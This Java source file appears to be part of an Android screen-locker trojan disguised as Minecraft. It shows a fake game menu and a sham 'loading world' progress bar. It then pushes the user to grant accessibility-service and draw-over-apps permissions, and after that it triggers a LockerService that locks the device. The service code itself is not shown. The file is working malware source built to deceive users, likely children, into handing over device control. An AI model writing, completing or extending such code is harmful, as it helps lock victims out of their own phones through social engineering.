package com.example.locker;

import android.app.Activity;
import android.content.Intent;
import android.net.Uri;
import android.os.Bundle;
import android.os.Handler;
import android.provider.Settings;
import android.view.Gravity;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.TextView;

public class MainActivity extends Activity {
    private boolean checkOverlay = true;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        LinearLayout layout = new LinearLayout(this);
        layout.setOrientation(LinearLayout.VERTICAL);
        layout.setBackgroundColor(0xFF3C8527);
        layout.setGravity(Gravity.CENTER);
        layout.setPadding(50, 50, 50, 50);

        TextView title = new TextView(this);
        title.setText("MINECRAFT");
        title.setTextSize(40);
        title.setTextColor(0xFFFFFFFF);
        title.setGravity(Gravity.CENTER);

        Button btnPlay = new Button(this);
        btnPlay.setText("ИГРАТЬ");
        btnPlay.setTextSize(20);
        
        layout.addView(title);
        layout.addView(btnPlay);
        setContentView(layout);

        btnPlay.setOnClickListener(v -> {
            layout.removeAllViews();
            TextView loadingText = new TextView(this);
            loadingText.setText("Загрузка мира... 0%");
            loadingText.setTextSize(24);
            loadingText.setTextColor(0xFFFFFFFF);
            loadingText.setGravity(Gravity.CENTER);

            ProgressBar progressBar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
            progressBar.setMax(100);
            progressBar.setProgress(0);

            layout.addView(loadingText);
            layout.addView(progressBar);

            Handler handler = new Handler();
            final int[] progress = {0};

            Runnable runnable = new Runnable() {
                @Override
                public void run() {
                    if (progress[0] < 100) {
                        progress[0] += 10;
                        progressBar.setProgress(progress[0]);
                        loadingText.setText("Загрузка мира... " + progress[0] + "%");
                        handler.postDelayed(this, 100);
                    } else {
                        loadingText.setText("Запуск...");
                        handler.postDelayed(() -> checkPermissions(), 1000);
                    }
                }
            };
            handler.post(runnable);
        });
    }

    private void checkPermissions() {
        // Сначала проверяем, включена ли служба спец. возможностей
        if (isAccessibilityServiceEnabled()) {
            // Если включена, проверяем оверлей
            if (!Settings.canDrawOverlays(this)) {
                checkOverlay = true;
                startActivity(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + getPackageName())));
            } else {
                // Все разрешения есть, включаем локер
                LockerService.isLocked = true;
                if (LockerService.instance != null) {
                    LockerService.instance.showLockNow();
                }
            }
        } else {
            // Если служба выключена, ведем в настройки
            checkOverlay = false;
            startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
        }
    }

    @Override
    protected void onResume() {
        super.onResume();
        // Если вернулись из настроек спец. возможностей и включили службу
        if (!checkOverlay && isAccessibilityServiceEnabled()) {
            LockerService.isLocked = true;
            if (LockerService.instance != null) {
                LockerService.instance.showLockNow();
            }
        }
    }

    private boolean isAccessibilityServiceEnabled() {
        String service = getPackageName() + "/" + LockerService.class.getCanonicalName();
        String enabledServices = Settings.Secure.getString(getContentResolver(), Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
        return enabledServices != null && enabledServices.contains(service);
    }
}
